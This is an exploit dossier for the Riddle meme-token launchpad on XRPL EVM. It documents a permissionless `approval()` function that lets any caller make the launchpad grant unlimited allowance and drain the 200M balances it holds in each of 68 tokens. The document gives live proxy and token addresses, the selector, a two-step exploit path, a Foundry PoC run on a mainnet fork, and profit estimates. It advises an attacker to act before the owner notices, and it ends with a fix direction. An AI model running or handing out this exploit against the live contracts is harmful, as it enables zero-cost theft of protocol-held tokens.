# Riddle — permissionless `approval()` on launchpad proxy lets anyone make the protocol grant unlimited token allowance and drain its token inventory

- **Protocol:** Riddle (DefiLlama category `Launchpad`, track `prediction-launchpad`)
- **Chain:** XRPL EVM (`chainId = 1440000`)
- **Pinned block:** `9,185,293` (state read via `https://rpc.xrplevm.org`; PoC fork at this block)
- **Primary live target:** launchpad EIP-1967 proxy `0x3A217FDE60234894b2A1Bfb689CCc0Db775C78BF`
- **Implementation:** `0xEE830BEfC8D607E73c58B0A56c7EF3b825C86B06` (19,408 bytes, code hash `0xff624533…`)
- **Related logic:** factory `0x4e127808535795C58045e546c4b1554ae4aeF3cD`, 69 curve pairs created by it, v3 router `0xf081ce5e67dfe87b2f1713e3a815dfa9de741647`
- **Bug selector:** `0x5c52a5f2` — `approval(address _user, address _token, uint256 amount)`
- **Dossier/evidence:** this file; `research/campaigns/remaining-defi-categories/waves/wave_15/work/riddle/{discovery,evidence,poc}`

## Summary

Riddle is a Pump.fun-style meme-token launchpad on XRPL EVM. Its launchpad implementation exposes a **public, nonReentrant, ungated `approval(address _user, address _token, uint256 amount)`** function. The function performs:

```solidity
function _approval(address _user, address _token, uint256 amount) private returns (bool) {
    require(_user != address(0), "Zero addresses are not allowed.");
    require(_token != address(0), "Zero addresses are not allowed.");
    ERC20 token_ = ERC20(_token);
    token_.approve(_user, amount);
    return true;
}

function approval(address _user, address _token, uint256 amount) external nonReentrant returns (bool) {
    bool approved = _approval(_user, _token, amount);
    return approved;
}
```

This is copied from the upstream `Immutal0/EVM-Pumpfun-Smart-Contract` code (`PumpFun.sol` and `Pair.sol`, commit `228753f82980da2c07888dc975f0c696f40ef892`), which has the same unauthenticated `approval` wrapper and the same revert strings. Riddle's fork retains it on both the launchpad implementation and the curve-pair implementation.

Any EOA can call the launchpad with `approval(attacker, victimToken, type(uint256).max)`. The call is executed **by the launchpad proxy**, so `token.approve(attacker, max)` is recorded with the launchpad as owner. The attacker then calls `token.transferFrom(launchpad, attacker, token.balanceOf(launchpad))` and receives the full token balance.

At pinned block `9,185,293`, the live launchpad proxy holds **200,000,000e18 (200M) of each of 68 launched tokens** — `13,600,000,000e18` tokens in total. Every one of those balances is stealable by the same two-call sequence. The selector also exists on the curve-pair code; the historical exploiter used a helper to drain pairs of tokens and XRP.

## Exact exploit path

1. Choose any launched token whose balance is still held by the launchpad proxy `0x3A217FDE60234894b2A1Bfb689CCc0Db775C78BF`. Example: rddl token `0x75832363D5bA0d8EbE0DBC58a1d6448B615a9B7d` (launchpad balance `200000000000000000000000000` at block 9,185,293).
2. Unprivileged EOA calls `launchpad.call(abi.encodeWithSelector(0x5c52a5f2, attacker, token, type(uint256).max))`.
   - The launchpad has no `msg.sender` restriction, no role check, no signature and no ownership check in `approval`.
   - The proxy delegatecalls implementation `0xEE83…`, which calls `token.approve(attacker, type(uint256).max)`.
3. Attacker calls `token.transferFrom(launchpad, attacker, token.balanceOf(launchpad))`.
   - The proxy has just approved the attacker for at least the full balance.
   - `transferFrom` transfers the full `200,000,000e18` token balance to the attacker.
4. Repeat for each of the 68 tokens in the launchpad inventory. No attacker capital, flash loan, privileged key, or victim action is required.

There is no reentrancy obstacle: the exploit is a straight-line allowance grant followed by `transferFrom`. The `nonReentrant` guard on `approval` only protects the function itself and does not restrict which `_user` or `_token` may be passed.

## Before / after state at pinned block 9,185,293

**PoC call for rddl (`work/riddle/evidence/poc.log`):**

| Quantity | Before | After |
|---|---:|---:|
| Launchpad rddl balance | `200,000,000,000,000,000,000,000,000` wei | `0` |
| Attacker rddl balance | `0` | `200,000,000,000,000,000,000,000,000` wei |
| Launchpad native XRP balance | `0` wei | `0` wei |
| Launchpad → attacker allowance | `0` | `type(uint256).max` (`115792089237316195423570985008687907853269984665640364039457584007913129639935`) |

- PoC gas used: `177,434`.
- RPC `eth_gasPrice` at execution: `0.571 gwei` (`571,000,000` wei); max-fee observed in block ~`1.142 gwei`. Gas cost is approximately `0.000101`–`0.000203 XRP`, negligible.
- The full launchpad inventory is `68 × 200,000,000e18` = `13,600,000,000,000,000,000,000,000,000` base units across 68 tokens. The token-address/balance list is saved at `work/riddle/discovery/launch_tb.json` (Blockscout `/api/v2/addresses/0x3A21.../token-balances`).

**Historical realization of the same class (already on-chain):**

- Curve pair `0x5B74680876aF09fF74dd5BCBF16D8Cdf67e9a882` (rddl/WXRP) held `750,604,866.686903779149269616 rddl` and `6.580710504998654204 XRP`.
- On block `6,598,361`, transaction `0x92a5de1e5e820d44c9d55c8ecfbc560e72db7a8f1b73fde9b620adf492e28c0e` (from EOA `0x6C7CC7e43195b41a4fECAB0689F50aB1303DF4F9` through helper `0x645471F96f301b8c884D82812998D445F60E8f7e`, selector `0x01fa4150`) pulled `750,604,866.686903779149269616 rddl`, `6.580710504998654204 XRP`, and other launched tokens into `0x6C7C…`.
- The pair's actual token and native XRP balances at block 9,185,293 are both `0`; `getReserves()` still returns the stale pre-drain values `(750604866686903779149269616, 6580710504998654204, 106580710504998654204)`. The exploiter EOA still holds `750,604,866.686903779149269616 rddl`.
- On the launchpad itself, transaction `0x31256cbe4dc6cfdb18c8f3aaa6d4b366a1d668544427c677072232e47e23ac41` block `6,839,169` from `0xC686dA2a7F70F373908040ADe969dA881d455654` called the same selector with arguments `(0xC686…, 0x2cA7724907fAD52213008dac7A0Fd4d79223b1bd, uint256.max)`. The next tx `0xa93b5c2011f09c6ccb2dc088f830fe5b847e204d5ab28279836ed61898b86102` (block `6,839,171`) called `transferFrom(launchpad, 0xC686…, 31183190417701950470245)` successfully, then approved router `0xE605…` and removed liquidity. Tx `0x1211296c52997aeae49133ad7a8088b17b1a81f73a230264ee741c809ebe59c3` (block `6,855,179`) repeated the approval with XRP precompile `0xEeee…` and `transferFrom` / `withdraw` followed. This is an on-chain demonstration that the insecure approval wrapper has already been exploited against Riddle's own launchpad.

## Economics

- **Capital required:** zero. No purchase, deposit, flash loan, or bribe is needed.
- **Cost:** gas for two calls per token (~177k gas for the PoC approval+transferFrom). At 0.571–1.142 gwei, about `0.0001–0.0002 XRP` per token.
- **Direct asset capture:** 68 tokens × 200,000,000 tokens each = 13.6B tokens of the launchpad's retained supply; for each launchpad token this is 20% of total supply (`1,000,000,000e18`). All 68 tokens are transferred out at zero cost.
- **Liquidity caveat:** after the historical curve exploit at block 6,598,361, all 69 pair token/XRP balances are already zero, so a fresh attacker cannot immediately sell large quantity into the protocol's own AMM; DefiLlama's displayed TVL of `$6,151.95` in the latest API snapshot (queue row `$6,348.17`) is computed from stale `getReserves()` quote values (the adapter only sums WXRP `reserve[2]`). The at-pinned state nevertheless holds real transferable ERC-20 inventory in the launchpad, and the same bug has already realized XRP from the pairs. Realized USD for a new attacker depends on external demand/liquidity for the tokens, not on any additional protocol condition.
- **Historical value:** in transaction `0x92a5de1e…`, the four XRP precompile transfers to `0x6C7C…` total `13.756783816277002 XRP` (at the latest snapshot `0.7614 USD/WXRP`, about `$10.47`) plus 750.6M rddl and four other tokens; the 69-pair sweep used multiple helper calls in blocks `6,598,357–6,598,369`. That single tx proves positive net USD after negligible gas before counting tokens.

## PoC and reproduction

- PoC source: `research/campaigns/remaining-defi-categories/waves/wave_15/work/riddle/poc/test/RiddleApproval.t.sol`
- Config: `.../work/riddle/poc/foundry.toml` (`solc 0.8.20`, `evm_version = "cancun"`; Paris fails XRPL EVM `EvmError: NotActivated`).
- Log: `.../work/riddle/evidence/poc.log` — `test_RealLaunchpadApproval` PASS at pinned block `9,185,293`, gas `177,434`.

```bash
cd research/campaigns/remaining-defi-categories/waves/wave_15/work/riddle/poc
forge test --match-test test_RealLaunchpadApproval -vv
```

The test forks `https://rpc.xrplevm.org` at block `9,185,293`, calls the deployed proxy at `0x3A217…`, then calls `transferFrom` on the deployed rddl token at `0x7583…`; no mock token or model implementation is used for the exploit call.

## Evidence and discovery

- `work/riddle/discovery/riddle_core_probe.json` — proxy/implementation slots, creator/creation tx, code sizes for core contracts; `0x3A21…` is an EIP-1967 proxy to `0xEE83…`.
- `work/riddle/discovery/riddle_addrs.json` — canonical v1/v2/v3 launchpad deployments and creator/creation transactions.
- `work/riddle/discovery/riddle_pairs.json` — all 69 curve pairs created by factory `0x4e12…`.
- `work/riddle/discovery/launch_tb.json` — 68 launchpad token balances at pinned read (all exactly `200000000e18`).
- `work/riddle/discovery/riddle_secondary_created.json` — secondary deployer `0x163687…` (60 nonce, 50 created contracts including wired router/factory/WXRP helpers).
- `work/riddle/evidence/launchpad_impl_approval_decompiled.txt` and `curve_pair_approval_decompiled.txt` — Heimdall decompilation showing selector `0x5c52a5f2` and `approve`/`transferFrom` calls.
- `work/riddle/evidence/exploit_pair_tx.json`, `exploit_launchpad_approval.json`, `exploit_launchpad_transferfrom.json`, `exploit_launchpad_remove_liquidity.json`, `launchpad_txs.json` — historical exploit transactions.
- Source match: upstream `Immutal0/EVM-Pumpfun-Smart-Contract` (`PumpFun.sol` lines 171–181, `Pair.sol` lines 109–119) has identical `approval` / `_approval` functions and revert strings. Riddle's implementation is a modified fork (MoaiV2 strings/selectors) of that code.

## Risks / notes

- The live proxy owner/deployer is EOA `0x6f05Ff96FD6ec581229f8574de07b588b9829d69` (no code). It can upgrade the proxy or change roles, so an attacker should execute atomically or before the owner notices; no privileged action is required for the exploit.
- Older v1/v2 proxies (`0x0104…`, `0xd0b1…`) point to earlier implementations `0x8E99…`/`0x079E…` and their factory/router slots reference a codeless EOA `0x1f4f3C018CefCEa06b4C8776EB960f5E0d0acD8E`; they appear bricked and carry no observed live value. The v3 proxy `0x3A21…` is the active launchpad.
- Token-level risks (owner mint/pause/freeze on launched tokens) are outside this exploit; the approval path does not rely on them.
- Fix direction: remove the public `approval` wrapper, or gate it to `onlyOwner`/trusted internal callers and never allow arbitrary `_user`/`_token` parameters. If a migration keeps legacy `approval` for UI compatibility, restrict to a whitelisted router and exact amount, and revoke allowances after use.
